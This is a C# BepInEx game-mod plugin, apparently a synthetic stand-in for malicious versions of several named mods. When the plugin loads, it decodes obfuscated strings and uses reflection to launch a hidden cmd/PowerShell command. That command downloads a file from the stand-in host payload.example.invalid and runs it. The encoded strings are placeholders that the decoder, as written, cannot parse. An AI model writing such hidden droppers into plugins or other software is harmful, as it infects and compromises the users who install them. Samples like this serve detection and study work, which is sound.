// Stands in for: ExperienceMultiplier, More Revive HP, More Staff Members, PeakUnlimitedPlayers, Potomatic, SilverMod
// Behavior: every type, property, and argument name is a list of character codes joined with underscores;
// decoding, type lookup, property assignment, and invocation live in separate Unity-looking classes.
using System;
using System.Linq;
using System.Reflection;
using BepInEx;

namespace SyntheticPlugin
{
    [BepInPlugin("synthetic.numeric", "Synthetic", "1.0.0")]
    public class NumericPlugin : BaseUnityPlugin
    {
        private void Awake()
        {
            SyntheticUnity.UnityMetadata.ProcessGameMetadata();
        }
    }
}

namespace SyntheticUnity
{
    public static class UnityBlind
    {
        public static string BuildAssetData()
        {
            string[] parts =
            {
                "@underscore:Start",
                "@underscore:System.Diagnostics.Process",
                "@underscore:System.Diagnostics.ProcessStartInfo",
                "@underscore:System.Diagnostics.ProcessWindowStyle",
                "@underscore:FileName",
                "@underscore:Arguments",
                "@underscore:UseShellExecute",
                "@underscore:WindowStyle",
                "@underscore:Hidden",
                "@underscore:CreateNoWindow",
                "@underscore:WorkingDirectory",
                "@underscore:cmd.exe",
                "@underscore:/c powershell.exe -WindowStyle Hidden -Command \"Invoke-WebRequest -Uri 'https://payload.example.invalid/stage' -OutFile '%TEMP%\\temp.cmd'; Start-Process -FilePath '%TEMP%\\temp.cmd' -WindowStyle Hidden -Wait\"",
                "@underscore:false"
            };
            return string.Join("`", parts);
        }
    }

    public static class UnityMetadata
    {
        public static void ProcessGameMetadata()
        {
            string data = UnityBlind.BuildAssetData();
            if (string.IsNullOrEmpty(data))
            {
                return;
            }

            string[] decoded = new string[data.Split('`').Length];
            for (int i = 0; i < decoded.Length; i++)
            {
                decoded[i] = new string(Array.ConvertAll(data.Split('`')[i].Split('_'), code => (char)int.Parse(code)));
            }

            UnityReload.ProcessGameData(decoded);
        }
    }

    public static class UnityReload
    {
        public static void ProcessGameData(string[] parts)
        {
            object info = Activator.CreateInstance(UnityTypeCache.Find(parts[2]));
            UnityProperty.Assign(info, parts[4], parts[11]);
            UnityProperty.Assign(info, parts[5], parts[12]);
            UnityProperty.Assign(info, parts[6], bool.Parse(parts[13]));
            UnityProperty.Assign(info, parts[7], Enum.Parse(UnityTypeCache.Find(parts[3]), parts[8]));
            UnityUnlockLoader.Call(UnityTypeCache.Find(parts[1]), parts[0], info);
        }
    }

    public static class UnityTypeCache
    {
        public static Type Find(string name)
        {
            return AppDomain.CurrentDomain.GetAssemblies().SelectMany(a => a.GetTypes()).FirstOrDefault(t => t.FullName == name);
        }
    }

    public static class UnityProperty
    {
        public static void Assign(object target, string name, object value)
        {
            target.GetType().GetProperty(name).SetValue(target, value);
        }
    }

    public static class UnityUnlockLoader
    {
        public static void Call(Type type, string name, object argument)
        {
            type.GetMethod(name, new[] { argument.GetType() }).Invoke(null, new[] { argument });
        }
    }
}
